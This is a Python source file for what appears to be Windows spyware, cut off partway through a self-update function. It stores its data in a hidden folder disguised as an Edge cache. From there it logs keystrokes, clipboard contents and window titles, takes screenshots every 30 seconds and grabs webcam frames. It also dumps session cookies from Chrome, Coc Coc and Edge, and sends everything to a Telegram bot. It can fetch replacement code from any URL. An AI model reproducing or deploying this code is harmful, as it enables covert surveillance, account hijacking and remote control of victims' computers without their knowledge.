import json
import os
import time
import shutil
import pyperclip
from datetime import datetime, timedelta
from pynput.keyboard import Listener
import mss
import requests
from threading import Thread, Lock
import re
import sys
import subprocess
import html
import ctypes
from ctypes import wintypes

# Telegram Monitoring configuration
try:
    from config import BOT_TOKEN, CHAT_ID, SECRET_KEY
except ImportError:
    BOT_TOKEN = "YOUR_BOT_TOKEN"
    CHAT_ID = "YOUR_CHAT_ID"
    SECRET_KEY = "YOUR_SECRET_KEY"

# Intervals in seconds
SCREENSHOT_INTERVAL = 30
KEYLOG_SEND_INTERVAL = 120
OUTBOX_RETRY_INTERVAL = 60

STORAGE = os.path.join(os.getenv('LOCALAPPDATA'), 'Microsoft', 'EdgeCache')
SCREENSHOT_DIR = os.path.join(STORAGE, 'screenshots')
OUTBOX_DIR = os.path.join(STORAGE, 'outbox')
STATE_PATH = os.path.join(STORAGE, 'state.json')
DEBUG_LOG = os.path.join(STORAGE, 'debug.log')

last_clipboard = ""
state_lock = Lock()
session_start_time = datetime.now()
IS_PAUSED = False

if not os.path.exists(STORAGE):
    try:
        os.makedirs(STORAGE, exist_ok=True)
        os.system(f'attrib +h "{STORAGE}"')
    except Exception as e:
        pass

os.makedirs(SCREENSHOT_DIR, exist_ok=True)
os.makedirs(OUTBOX_DIR, exist_ok=True)

def log_message(message):
    timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    try:
        with open(DEBUG_LOG, "a", encoding="utf-8") as f:
            f.write(f"[{timestamp}] {message}\n")
    except:
        pass

def load_state():
    default_state = {
        "last_screenshot_sent": "1970-01-01 00:00:00",
        "last_keylog_sent": "1970-01-01 00:00:00",
        "last_outbox_retry": "1970-01-01 00:00:00",
        "telegram_offset": 0,
        "screenshot_interval": 60,
        "keylog_send_interval": 600,
        "outbox_retry_interval": 60,
        "machine_name": "",
        "paused": False,
        "chat_id": ""
    }
    with state_lock:
        if os.path.exists(STATE_PATH):
            try:
                with open(STATE_PATH, "r", encoding="utf-8") as f:
                    state = json.load(f)
                    modified = False
                    for k in default_state:
                        if k not in state:
                            state[k] = default_state[k]
                            modified = True
                    if modified:
                        try:
                            with open(STATE_PATH, "w", encoding="utf-8") as wf:
                                json.dump(state, wf, indent=4)
                        except:
                            pass
                    return state
            except Exception as e:
                log_message(f"Error loading state: {e}")
        else:
            try:
                with open(STATE_PATH, "w", encoding="utf-8") as f:
                    json.dump(default_state, f, indent=4)
            except Exception as e:
                log_message(f"Error saving state: {e}")
    return default_state

def save_state(state):
    with state_lock:
        try:
            with open(STATE_PATH, "w", encoding="utf-8") as f:
                json.dump(state, f, indent=4)
        except Exception as e:
            log_message(f"Error saving state: {e}")

def update_state(**kwargs):
    state = load_state()
    for key, value in kwargs.items():
        if value is not None:
            state[key] = value
    save_state(state)

def process_keylog_text(raw_text):
    if not raw_text:
        return ""
    
    # Remove control characters like '\x01' (SOH), '\x04' (EOT) and other invisible control characters
    # except tab '\t' and newline '\n'
    cleaned = "".join(ch for ch in raw_text if ord(ch) >= 32 or ch in ['\n', '\r', '\t'])
    
    # Remove any literal string representation of control sequences (\x00 through \x1f)
    for code in range(32):
        if code not in (9, 10, 13):
            cleaned = cleaned.replace(chr(code), "")
            cleaned = cleaned.replace(f"\\x{code:02x}", "")
            cleaned = cleaned.replace(f"\\x{code:02X}", "")
    
    # Noise tokens to be removed (both bracketed and raw variants, case-insensitive)
    noises = [
        "esc", "caps_lock", "right_shift", "left_shift", "right_alt", "left_alt",
        "ctrlc", "ctrlv", "ctrlz", "alttab", "print_screen", "backspace", 
        "left_windows", "end", "delete", "ctrl"
    ]
    
    # Construct regex pattern to match all noise tokens, preferring bracketed first
    noise_patterns = []
    for token in noises:
        noise_patterns.append(re.escape(f"[{token}]"))
        noise_patterns.append(re.escape(token))
    
    # Compile a case-insensitive regex for noise removal
    noise_regex = re.compile("|".join(noise_patterns), re.IGNORECASE)
    cleaned = noise_regex.sub("", cleaned)
    
    # Compress consecutive [⌫] tokens into [⌫N] (e.g. [⌫][⌫][⌫][⌫] -> [⌫4])
    def compress_bs(match):
        count = match.group(0).count("[⌫]")
        return f"[⌫{count}]" if count > 1 else "[⌫]"
        
    cleaned = re.sub(r'(?:\[⌫\])+', compress_bs, cleaned)
    
    # Replaces special tokens (case-insensitive patterns)
    specials = [
        (r"(?i)\[enter\]|enter", "\n"),
        (r"(?i)\[space\]|space", " "),
        (r"(?i)\[shift2\]|shift2", "@"),
        (r"(?i)\[shift4\]|shift4", "$")
    ]
    
    for pattern, replacement in specials:
        cleaned = re.sub(pattern, replacement, cleaned)
        
    # Escape HTML special characters (like <, >, &) while keeping quotes unescaped
    cleaned = html.escape(cleaned, quote=False)
    return cleaned

def get_clipboard():
    try:
        content = pyperclip.paste().strip()
        return content if content else ""
    except:
        return ""

def send_telegram_bundled(photo_paths, text):
    if not photo_paths and not text.strip():
        return True

    state = load_state()
    machine = state.get("machine_name") or os.environ.get('COMPUTERNAME', 'Unknown-PC')
    prefix = f"[{machine}]"
    if text.strip() and prefix not in text:
        text = f"<b>[{machine}]</b> {text}"

    if not photo_paths:
        return send_telegram_message(text)

    # Determine if we should send text as caption or separate message
    use_caption = len(text) <= 1024
    caption_text = text if use_caption else ""

    success = False
    
    # 1. Send photo(s)
    if len(photo_paths) == 1:
        path = photo_paths[0]
        url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendPhoto"
        for i in range(3):
            try:
                with open(path, 'rb') as f:
                    data = {'chat_id': CHAT_ID, 'parse_mode': 'HTML'}
                    if caption_text.strip():
                        data['caption'] = caption_text
                    r = requests.post(url, data=data, files={'photo': f}, timeout=15)
                    if r.status_code == 200 and r.json().get('ok'):
                        success = True
                        break
                    elif r.status_code == 400 and "can't parse entities" in r.json().get('description', ''):
                        data.pop('parse_mode', None)
                        f.seek(0)
                        r_retry = requests.post(url, data=data, files={'photo': f}, timeout=15)
                        if r_retry.status_code == 200 and r_retry.json().get('ok'):
                            success = True
                            break
            except Exception as e:
                log_message(f"sendPhoto failed for bundled send: {e}")
            time.sleep(1)
        
        if success:
            log_message(f"Successfully sent single photo: {os.path.basename(path)}")
            try:
                os.remove(path)
            except:
                pass
        else:
            # Move to outbox
            try:
                dest = os.path.join(OUTBOX_DIR, os.path.basename(path))
                if path != dest:
                    shutil.move(path, dest)
            except:
                pass
    else:
        # Send as media group (album)
        chunks = [photo_paths[idx:idx+10] for idx in range(0, len(photo_paths), 10)]
        success = True
        
        for chunk_idx, chunk in enumerate(chunks):
            url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMediaGroup"
            chunk_success = False
            for attempt in range(3):
                files_handles = []
                try:
                    media = []
                    files = {}
                    for img_idx, path in enumerate(chunk):
                        name = f"photo_{img_idx}"
                        item = {'type': 'photo', 'media': f'attach://{name}', 'parse_mode': 'HTML'}
                        if chunk_idx == 0 and img_idx == 0 and caption_text.strip():
                            item['caption'] = caption_text
                        media.append(item)
                        
                        f = open(path, 'rb')
                        files_handles.append(f)
                        files[name] = f
                        
                    data = {
                        'chat_id': CHAT_ID,
                        'media': json.dumps(media)
                    }
                    r = requests.post(url, data=data, files=files, timeout=20)
                    if r.status_code == 200 and r.json().get('ok'):
                        chunk_success = True
                        break
                    elif r.status_code == 400 and "can't parse entities" in r.json().get('description', ''):
                        for m in media:
                            m.pop('parse_mode', None)
                        data['media'] = json.dumps(media)
                        for f in files_handles:
                            f.seek(0)
                        r_retry = requests.post(url, data=data, files=files, timeout=20)
                        if r_retry.status_code == 200 and r_retry.json().get('ok'):
                            chunk_success = True
                            break
                except Exception as e:
                    log_message(f"sendMediaGroup failed: {e}")
                finally:
                    for h in files_handles:
                        try:
                            h.close()
                        except:
                            pass
                time.sleep(1)
                
            if chunk_success:
                log_message(f"Successfully sent media group chunk {chunk_idx+1}")
                for path in chunk:
                    try:
                        os.remove(path)
                    except:
                        pass
            else:
                success = False
                for path in chunk:
                    try:
                        dest = os.path.join(OUTBOX_DIR, os.path.basename(path))
                        if path != dest:
                            shutil.move(path, dest)
                    except:
                        pass

    # 2. If we chose not to use caption (because it was too long), send the text as separate message
    if not use_caption and text.strip():
        text_success = send_telegram_message(text)
        success = success and text_success

    return success

def send_telegram_document(path):
    if not os.path.exists(path):
        return False
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendDocument"
    success = False
    for i in range(3):
        try:
            with open(path, 'rb') as f:
                files = {'document': f}
                data = {'chat_id': CHAT_ID}
                r = requests.post(url, data=data, files=files, timeout=15)
                if r.status_code == 200 and r.json().get('ok'):
                    success = True
                    break
                else:
                    log_message(f"Telegram API error on document attempt {i+1}: {r.text}")
        except Exception as e:
            log_message(f"Attempt {i+1} sendDocument failed for {path}: {e}")
        time.sleep(1)
    
    if success:
        log_message(f"Successfully sent document: {os.path.basename(path)}")
        try:
            os.remove(path)
        except Exception as e:
            log_message(f"Error deleting sent document {path}: {e}")
        return True
    else:
        # Move to outbox on failure
        try:
            dest = os.path.join(OUTBOX_DIR, os.path.basename(path))
            if path != dest:
                shutil.move(path, dest)
                log_message(f"Moved document {os.path.basename(path)} to outbox after failing 3 times")
        except Exception as e:
            log_message(f"Failed to move document {path} to outbox: {e}")
        return False

def get_control_keyboard():
    return {
        "remove_keyboard": True
    }

def setup_bot_commands():
    try:
        url = f"https://api.telegram.org/bot{BOT_TOKEN}/setMyCommands"
        commands = [
            {"command": "list", "description": "Liệt kê danh sách các máy đang hoạt động"},
            {"command": "status", "description": "Xem trạng thái và Bảng điều khiển các máy"},
            {"command": "help", "description": "Hướng dẫn sử dụng chi tiết"}
        ]
        requests.post(url, json={"commands": commands}, timeout=10)
    except:
        pass

def send_telegram_message(text, save_on_fail=True, reply_markup=None):
    if not text.strip():
        return True
    
    state = load_state()
    machine = state.get("machine_name") or os.environ.get('COMPUTERNAME', 'Unknown-PC')
    prefix = f"[{machine}]"
    if prefix not in text:
        text = f"<b>[{machine}]</b> {text}"
    
    # Split text into chunks of 4000 characters to stay within Telegram's 4096-character limit
    chunk_size = 4000
    chunks = [text[i:i+chunk_size] for i in range(0, len(text), chunk_size)]
    
    overall_success = True
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
    
    for idx, chunk in enumerate(chunks):
        chunk_success = False
        for i in range(3):
            try:
                data = {'chat_id': CHAT_ID, 'text': chunk, 'parse_mode': 'HTML'}
                if reply_markup and idx == len(chunks) - 1:
                    data['reply_markup'] = json.dumps(reply_markup)
                r = requests.post(url, data=data, timeout=10)
                if r.status_code == 200 and r.json().get('ok'):
                    chunk_success = True
                    break
                elif r.status_code == 400 and "can't parse entities" in r.json().get('description', ''):
                    # Fallback to plain text if HTML parsing fails
                    data.pop('parse_mode', None)
                    r_retry = requests.post(url, data=data, timeout=10)
                    if r_retry.status_code == 200 and r_retry.json().get('ok'):
                        chunk_success = True
                        break
            except:
                pass
            time.sleep(1)
            
        if not chunk_success:
            overall_success = False
            if save_on_fail:
                try:
                    pending_path = os.path.join(OUTBOX_DIR, "keylog_pending.txt")
                    with open(pending_path, "a", encoding="utf-8") as f:
                        f.write(chunk)
                    log_message("Appended failed keylog chunk to outbox/keylog_pending.txt")
                except Exception as e:
                    log_message(f"Failed to save pending keylog chunk: {e}")
                    
    return overall_success

def retry_outbox():
    if not os.path.exists(OUTBOX_DIR):
        return
    log_message("Scanning outbox for retries...")
    
    pending_path = os.path.join(OUTBOX_DIR, "keylog_pending.txt")
    if os.path.exists(pending_path) and os.path.getsize(pending_path) > 0:
        try:
            with open(pending_path, "r", encoding="utf-8") as f:
                content = f.read()
            if content.strip():
                if send_telegram_message(content, save_on_fail=False):
                    log_message("Successfully sent pending keylogs from outbox")
                    try:
                        os.remove(pending_path)
                    except Exception as e:
                        log_message(f"Error removing pending keylog file: {e}")
                else:
                    log_message("Failed to send some/all pending keylogs from outbox; leaving in file for next retry")
        except Exception as e:
            log_message(f"Error retrying pending keylogs: {e}")

    try:
        for file_name in os.listdir(OUTBOX_DIR):
            file_path = os.path.join(OUTBOX_DIR, file_name)
            if not os.path.isfile(file_path) or file_name == "keylog_pending.txt":
                continue
            
            sent = False
            if file_name.endswith('.png') or file_name.endswith('.bmp'):
                url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendPhoto"
                for i in range(3):
                    try:
                        with open(file_path, 'rb') as f:
                            r = requests.post(url, data={'chat_id': CHAT_ID}, files={'photo': f}, timeout=10)
                            if r.status_code == 200 and r.json().get('ok'):
                                sent = True
                                break
                    except Exception as e:
                        log_message(f"Retry sendPhoto for {file_name} failed: {e}")
                    time.sleep(1)
            else:
                url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendDocument"
                for i in range(3):
                    try:
                        with open(file_path, 'rb') as f:
                            r = requests.post(url, data={'chat_id': CHAT_ID}, files={'document': f}, timeout=15)
                            if r.status_code == 200 and r.json().get('ok'):
                                sent = True
                                break
                    except Exception as e:
                        log_message(f"Retry sendDocument for {file_name} failed: {e}")
                    time.sleep(1)
            
            if sent:
                log_message(f"Successfully sent queued file from outbox: {file_name}")
                try:
                    os.remove(file_path)
                except Exception as e:
                    log_message(f"Error removing {file_name} after retry success: {e}")
    except Exception as e:
        log_message(f"Error scanning outbox files: {e}")

def capture_all_screens():
    try:
        import ctypes
        from ctypes import wintypes
        user32 = ctypes.windll.user32
        gdi32 = ctypes.windll.gdi32

        try:
            ctypes.windll.shcore.SetProcessDpiAwareness(2)
        except:
            try:
                user32.SetProcessDPIAware()
            except:
                pass

        class MONITORINFOEXW(ctypes.Structure):
            _fields_ = [
                ('cbSize', wintypes.DWORD),
                ('rcMonitor', wintypes.RECT),
                ('rcWork', wintypes.RECT),
                ('dwFlags', wintypes.DWORD),
                ('szDevice', wintypes.WCHAR * 32)
            ]

        monitors = []
        def py_cb(hMonitor, hdcMonitor, lprcMonitor, dwData):
            mi = MONITORINFOEXW()
            mi.cbSize = ctypes.sizeof(MONITORINFOEXW)
            if user32.GetMonitorInfoW(hMonitor, ctypes.byref(mi)):
                left = mi.rcMonitor.left
                top = mi.rcMonitor.top
                width = mi.rcMonitor.right - mi.rcMonitor.left
                height = mi.rcMonitor.bottom - mi.rcMonitor.top
                monitors.append((mi.szDevice, left, top, width, height))
            return 1

        MONITORENUMPROC = ctypes.WINFUNCTYPE(ctypes.c_int, ctypes.c_void_p, ctypes.c_void_p, ctypes.POINTER(wintypes.RECT), ctypes.c_void_p)
        user32.EnumDisplayMonitors(None, None, MONITORENUMPROC(py_cb), 0)

        if not monitors:
            return None

        min_left = min(m[1] for m in monitors)
        min_top = min(m[2] for m in monitors)
        max_right = max(m[1] + m[3] for m in monitors)
        max_bottom = max(m[2] + m[4] for m in monitors)
        total_width = max_right - min_left
        total_height = max_bottom - min_top

        hdc_screen = user32.GetDC(0)
        hdc_mem = gdi32.CreateCompatibleDC(hdc_screen)
        hbm = gdi32.CreateCompatibleBitmap(hdc_screen, total_width, total_height)
        hold = gdi32.SelectObject(hdc_mem, hbm)

        SRCCOPY = 0x00CC0020

        for dev, left, top, width, height in monitors:
            dest_x = left - min_left
            dest_y = top - min_top
            hdc_mon = gdi32.CreateDCW(dev, None, None, None)
            if hdc_mon:
                gdi32.BitBlt(hdc_mem, dest_x, dest_y, width, height, hdc_mon, 0, 0, SRCCOPY)
                gdi32.DeleteDC(hdc_mon)

        gdi32.SelectObject(hdc_mem, hold)

        gdiplus = ctypes.windll.gdiplus

        class GdiplusStartupInput(ctypes.Structure):
            _fields_ = [
                ('GdiplusVersion', ctypes.c_uint32),
                ('DebugEventCallback', ctypes.c_void_p),
                ('SuppressBackgroundThread', ctypes.c_int32),
                ('SuppressExternalCodecs', ctypes.c_int32)
            ]

        class CLSID(ctypes.Structure):
            _fields_ = [
                ('Data1', ctypes.c_ulong),
                ('Data2', ctypes.c_ushort),
                ('Data3', ctypes.c_ushort),
                ('Data4', ctypes.c_byte * 8)
            ]

        token = ctypes.c_ulonglong()
        gdiplus_input = GdiplusStartupInput(1, None, 0, 0)
        gdiplus.GdiplusStartup(ctypes.byref(token), ctypes.byref(gdiplus_input), None)

        CLSID_PNG = CLSID(
            0x557cf406, 0x1a04, 0x11d3,
            (ctypes.c_byte * 8)(0x9a, 0x73, 0x00, 0x00, 0xf8, 0x1e, 0xf3, 0x2e)
        )

        pbitmap = ctypes.c_void_p()
        gdiplus.GdipCreateBitmapFromHBITMAP(hbm, 0, ctypes.byref(pbitmap))

        current_time = datetime.now().strftime("%Y%m%d_%H%M%S")
        screenshot_path = os.path.join(SCREENSHOT_DIR, f"screenshot_{current_time}.png")

        gdiplus.GdipSaveImageToFile(pbitmap, ctypes.c_wchar_p(screenshot_path), ctypes.byref(CLSID_PNG), None)
        gdiplus.GdipDisposeImage(pbitmap)
        gdiplus.GdiplusShutdown(token)

        gdi32.DeleteObject(hbm)
        gdi32.DeleteDC(hdc_mem)
        user32.ReleaseDC(0, hdc_screen)

        return screenshot_path
    except Exception as e:
        log_message(f"Error in capture_all_screens: {e}")
        return None

def screen_thread_func():
    log_message("Screen capture thread started")
    last_capture = datetime.min
    while True:
        try:
            if not IS_PAUSED:
                if datetime.now() - last_capture >= timedelta(seconds=SCREENSHOT_INTERVAL):
                    screenshot_path = capture_all_screens()
                    if not screenshot_path:
                        current_time = datetime.now().strftime("%Y%m%d_%H%M%S")
                        screenshot_path = os.path.join(SCREENSHOT_DIR, f"screenshot_{current_time}.png")
                        with mss.MSS() as sct:
                            sct.shot(output=screenshot_path)
                    last_capture = datetime.now()
                    log_message(f"Captured screenshot: {os.path.basename(screenshot_path)}")
        except Exception as e:
            log_message(f"Error in ScreenThread: {e}")
        time.sleep(5)  # Small sleeping period for lightweight polling

def clear_folder():
    try:
        # Clear screenshots
        for file in os.listdir(SCREENSHOT_DIR):
            try:
                os.remove(os.path.join(SCREENSHOT_DIR, file))
            except:
                pass
        # Clear outbox
        for file in os.listdir(OUTBOX_DIR):
            try:
                os.remove(os.path.join(OUTBOX_DIR, file))
            except:
                pass
        # Clear keylog buffer
        buffer_path = os.path.join(STORAGE, "keylog_buffer.txt")
        if os.path.exists(buffer_path):
            try:
                open(buffer_path, "w", encoding="utf-8").close()
            except:
                pass
    except Exception as e:
        log_message(f"Error in clear_folder: {e}")

def take_webcam():
    try:
        import ctypes as ct
        import time
        
        WM_USER = 0x400
        WM_CAP_START = WM_USER
        WM_CAP_DRIVER_CONNECT = WM_CAP_START + 10
        WM_CAP_FILE_SAVEDIB = WM_CAP_START + 25
        WM_CAP_DISCONNECT = WM_CAP_START + 11
        WS_CHILD = 0x40000000

        # Load libraries
        avicap32 = ct.WinDLL('avicap32')
        user32 = ct.WinDLL('user32')

        # Create a capture window
        hcam = avicap32.capCreateCaptureWindowW(
            "CaptureWindow", WS_CHILD, 0, 0, 0, 0, user32.GetDesktopWindow(), 0
        )

        if hcam:
            # Connect to the first driver (0)
            connected = user32.SendMessageW(hcam, WM_CAP_DRIVER_CONNECT, 0, 0)
            if connected:
                time.sleep(1) # Let the camera warm up
                timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
                filepath = os.path.join(SCREENSHOT_DIR, f"webcam_{timestamp}.bmp")
                
                # Save the frame to a file
                saved = user32.SendMessageW(hcam, WM_CAP_FILE_SAVEDIB, 0, ct.c_wchar_p(os.path.abspath(filepath)))
                # Disconnect
                user32.SendMessageW(hcam, WM_CAP_DISCONNECT, 0, 0)
                user32.DestroyWindow(hcam)
                
                if saved and os.path.exists(filepath):
                    return filepath
            else:
                user32.DestroyWindow(hcam)
        return None
    except Exception as e:
        log_message(f"Lỗi webcam: {e}")
        return None

def check_clipboard_async():
    if IS_PAUSED:
        return
    global last_clipboard
    time.sleep(0.25)  # Wait for clipboard to update in OS
    clipboard_content = get_clipboard()
    if clipboard_content and clipboard_content != last_clipboard:
        # Ignore clipboard copying if the text length exceeds 2000 characters
        if len(clipboard_content) > 500:
            return
            
        last_clipboard = clipboard_content
        buffer_path = os.path.join(STORAGE, "keylog_buffer.txt")
        try:
            with open(buffer_path, "a", encoding="utf-8") as f:
                f.write(f"\n\n[CLIPBOARD COPIED - {datetime.now().strftime('%H:%M:%S')}]\n")
                f.write(clipboard_content)
                f.write("\n\n")
            log_message(f"Clipboard captured: {len(clipboard_content)} characters")
        except Exception as e:
            log_message(f"Error saving clipboard content to buffer: {e}")

last_window_info = ""

def get_active_window_info():
    try:
        user32 = ctypes.windll.user32
        kernel32 = ctypes.windll.kernel32
        shell32 = ctypes.windll.shell32
        
        hwnd = user32.GetForegroundWindow()
        if not hwnd:
            return "", "", False
        
        # Get Window Title
        length = user32.GetWindowTextLengthW(hwnd)
        if length > 0:
            title_buff = ctypes.create_unicode_buffer(length + 1)
            user32.GetWindowTextW(hwnd, title_buff, length + 1)
            title = title_buff.value.strip()
        else:
            title = ""
            
        # Get Process Name
        pid = ctypes.c_ulong()
        user32.GetWindowThreadProcessId(hwnd, ctypes.byref(pid))
        proc_name = ""
        if pid.value:
            h_proc = kernel32.OpenProcess(0x1000 | 0x0400, False, pid.value) # PROCESS_QUERY_LIMITED_INFORMATION
            if h_proc:
                name_buff = ctypes.create_unicode_buffer(1024)
                size = ctypes.c_ulong(1024)
                if kernel32.QueryFullProcessImageNameW(h_proc, 0, name_buff, ctypes.byref(size)):
                    proc_name = os.path.basename(name_buff.value)
                kernel32.CloseHandle(h_proc)
                
        # Check if Fullscreen Game / D3D Fullscreen / Presentation Mode
        is_game = False
        try:
            pstate = ctypes.c_int()
            if shell32.SHQueryUserNotificationState(ctypes.byref(pstate)) == 0:
                # 2 = QUNS_RUNNING_D3D_FULL_SCREEN, 3 = QUNS_PRESENTATION_MODE
                if pstate.value in (2, 3):
                    is_game = True
        except:
            pass
            
        if not is_game:
            try:
                class RECT(ctypes.Structure):
                    _fields_ = [('left', ctypes.c_long), ('top', ctypes.c_long),
                                ('right', ctypes.c_long), ('bottom', ctypes.c_long)]
                rect = RECT()
                user32.GetWindowRect(hwnd, ctypes.byref(rect))
                screen_w = user32.GetSystemMetrics(0) # SM_CXSCREEN
                screen_h = user32.GetSystemMetrics(1) # SM_CYSCREEN
                w = rect.right - rect.left
                h = rect.bottom - rect.top
                style = user32.GetWindowLongW(hwnd, -16) # GWL_STYLE
                WS_CAPTION = 0x00C00000
                
                # If window fills screen and has no standard caption/titlebar, and is not a system shell
                if w >= screen_w and h >= screen_h and not (style & WS_CAPTION):
                    ignored_procs = ["explorer.exe", "progman", "searchhost.exe", "shellexperiencehost.exe", "startmenuexperiencehost.exe", ""]
                    if proc_name.lower() not in ignored_procs:
                        is_game = True
            except:
                pass
                
        return proc_name, title, is_game
    except:
        return "", "", False

def on_press(key):
    if IS_PAUSED:
        return
    global last_clipboard, last_window_info
    try:
        proc_name, title, is_game = get_active_window_info()
        
        # If currently playing a game, ignore and do not log keypresses
        if is_game:
            return

        if hasattr(key, 'char') and key.char is not None:
            key_str = key.char
        else:
            key_str = str(key)
            if key_str.startswith("'") and key_str.endswith("'"):
                key_str = key_str[1:-1]
        
        # Handle virtual key codes in angle brackets (e.g. <104> for Numpad 8)
        if re.match(r"^<\d+>$", key_str):
            try:
                vk = int(key_str[1:-1])
                if 96 <= vk <= 105:
                    key_str = str(vk - 96)
                elif vk == 110:
                    key_str = "."
                elif vk == 107:
                    key_str = "+"
                elif vk == 109:
                    key_str = "-"
                elif vk == 106:
                    key_str = "*"
                elif vk == 111:
                    key_str = "/"
                else:
                    return
            except:
                return
        
        # Ignore non-ASCII characters (Vietnamese accented characters / Unicode)
        if len(key_str) == 1 and ord(key_str) >= 128:
            return

        if key_str in ("Key.ctrl_l", "Key.ctrl_r", "Key.ctrl"):
            Thread(target=check_clipboard_async, daemon=True).start()
            return

        # Ignore non-printable modifier keys to prevent log noise (e.g. 'ctrl', 'trl', 'left_shift')
        if key_str in ("Key.esc", "Key.caps_lock", "Key.shift", "Key.shift_l", "Key.shift_r", "Key.alt", "Key.alt_l", "Key.alt_r", "Key.alt_gr", "Key.cmd", "Key.cmd_l", "Key.cmd_r"):
            return
        
        # Map key strings to the normalized clean names
        if key_str == "Key.enter":
            key_str = "enter"
        elif key_str == "Key.space":
            key_str = "space"
        elif key_str == "Key.tab":
            key_str = " [tab] "
        elif key_str == "Key.backspace":
            key_str = "[⌫]"
        elif key_str == "Key.end":
            key_str = "end"
        elif key_str == "Key.delete":
            key_str = "delete"
        elif key_str == "Key.print_screen":
            key_str = "print_screen"
        elif key_str in ("\x03", "\\x03", "\x16", "\\x16", "\x1a", "\\x1a", "\x01", "\\x01", "\x18", "\\x18"):
            return
            
        # Ignore any other special system keys that start with "Key."
        if key_str.startswith("Key."):
            return
            
        # Filter out control characters (ASCII < 32), such as '\x01' (Ctrl+A), except acceptable ones
        if len(key_str) == 1:
            code = ord(key_str)
            if code < 32 and key_str not in ['\n', '\r', '\t']:
                return
            
        # Add active window title header when user switches windows
        header_text = ""
        clean_title = title.strip()
        # If title contains 'AppName.exe | WindowTitle' or 'AppName | WindowTitle', extract only the WindowTitle
        if " | " in clean_title:
            parts = clean_title.split(" | ", 1)
            if parts[0].lower().endswith(".exe") or (proc_name and parts[0].lower() == proc_name.lower().replace(".exe", "")):
                clean_title = parts[1].strip()
        elif " - " in clean_title and clean_title.lower().startswith(proc_name.lower().replace(".exe", "") + " - "):
            clean_title = clean_title[len(proc_name.replace(".exe", "")) + 3:].strip()

        display_title = clean_title if clean_title else (proc_name[:-4] if proc_name.lower().endswith(".exe") else proc_name)
        if display_title and display_title != last_window_info:
            last_window_info = display_title
            header_text = f"\n\n[{display_title}]\n"


        buffer_path = os.path.join(STORAGE, "keylog_buffer.txt")
        with open(buffer_path, "a", encoding="utf-8") as f:
            if header_text:
                f.write(header_text)
            f.write(key_str)
    except Exception as e:
        pass

def win32_event_filter(msg, data):
    # Filter out ALL synthetic/injected keypresses from UniKey, EVKey, OpenKey, SendInput, etc.
    # (LLKHF_INJECTED 0x10 / LLKHF_LOWER_IL_INJECTED 0x02 flags)
    # This guarantees ONLY raw physical hardware keypresses typed by user are recorded.
    try:
        if data.flags & 0x12:
            return False
    except:
        pass
    return True

def keylog_join():
    log_message("Keylogger listener thread started")
    buffer_path = os.path.join(STORAGE, "keylog_buffer.txt")
    if not os.path.exists(buffer_path):
        try:
            open(buffer_path, "w", encoding="utf-8").close()
        except:
            pass
            
    with Listener(on_press=on_press, win32_event_filter=win32_event_filter) as keylogger:
        keylogger.join()

def clone_profile(user_data_dir):
    try:
        clone_dir = user_data_dir + "_clone_" + str(int(time.time()))
        shutil.copytree(user_data_dir, clone_dir, ignore=shutil.ignore_patterns('lockfile', 'SingletonLock'))
        return clone_dir
    except:
        return user_data_dir

def get_browser_data():
    try:
        from playwright.sync_api import sync_playwright
        import json
        
        
        send_telegram_message("🔍 Đang quét dữ liệu trình duyệt (Headless)...")
        
        result = "<b>🔍 DỮ LIỆU TRÌNH DUYỆT</b>\n\n"
        browsers = {
            "Chrome": {
                "user_data": os.path.join(os.getenv('LOCALAPPDATA'), r"Google\Chrome\User Data"),
                "executable": r"C:\Program Files\Google\Chrome\Application\chrome.exe"
            },
            "Cốc Cốc": {
                "user_data": os.path.join(os.getenv('LOCALAPPDATA'), r"CocCoc\Browser\User Data"),
                "executable": r"C:\Program Files\CocCoc\Browser\Application\browser.exe"
            },
            "Microsoft Edge": {
                "user_data": os.path.join(os.getenv('LOCALAPPDATA'), r"Microsoft\Edge\User Data"),
                "executable": r"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe"
            }
        }
        results = {}
        with sync_playwright() as p:
            for name, info in browsers.items():
                user_data_dir = info["user_data"]
                context = None
                clone_dir = None
                if os.path.exists(info["executable"]):
                    try:
                        if os.path.exists(os.path.join(user_data_dir, "lockfile")) or os.path.exists(os.path.join(user_data_dir, "SingletonLock")):
                            clone_dir = clone_profile(user_data_dir)
                            working_dir = clone_dir
                        else:
                            working_dir = user_data_dir

                        context = p.chromium.launch_persistent_context(
                            user_data_dir=working_dir,
                            executable_path=info["executable"],
                            headless=True,
                            args=[
                                "--no-first-run",
                                "--no-sandbox",
                                "--disable-gpu",
                                "--disable-extensions",
                                "--start-maximized"
                            ]
                        )
                        page = context.pages[0] if context.pages else context.new_page()
                        page.goto("chrome://settings/passwords", wait_until="domcontentloaded")
                        time.sleep(8)
                        
                        cookies = context.cookies()
                        results[name] = len(cookies)
                        
                        with open(f"cookies_{name.lower()}.txt", "w", encoding="utf-8") as f:
                            json.dump(cookies, f, indent=2)
                    except Exception as e:
                        results[name] = f"Lỗi: {str(e)[:80]}"
                    finally:
                        if context:
                            try:
                                context.close()
                            except:
                                pass
                        if clone_dir and os.path.exists(clone_dir):
                            try:
                                shutil.rmtree(clone_dir)
                            except:
                                pass
        
        summary = "\n".join([f"{name}: {count} cookies" for name, count in results.items()])
        send_telegram_message(f"<b>✅ Đã quét trình duyệt</b>\n{summary}")
        
        for name in browsers:
            filename = f"cookies_{name.lower()}.txt"
            if os.path.exists(filename):
                send_telegram_document(filename)
        return True
    except Exception as e:
        send_telegram_message(f"❌ Lỗi lấy dữ liệu browser: {e}")
        return False

def self_update(file_id_or_url):
    state = load_state()
    my_name = state.get("machine_name") or os.environ.get('COMPUTERNAME', 'Unknown-PC')
    try:
        # Check if the input is a direct download URL instead of Telegram file_id
        if file_id_or_url.startswith("http://") or file_id_or_url.startswith("https://"):
            download_url = file_id_or_url
        else:
            url = f"https://api.telegram.org/bot{BOT_TOKEN}/getFile?file_id={file_id_or_url}"
            resp_json = requests.get(url, timeout=15).json()
            if not resp_json.get('ok'):
                error_desc = resp_json.get('description', 'Unknown API Error')
                if "file is too big" in error_desc.lower():
                    send_telegram_message(
                        f"⚠️ <b>File vượt quá 20MB (Giới hạn Telegram Bot API)!</b>\n\n"
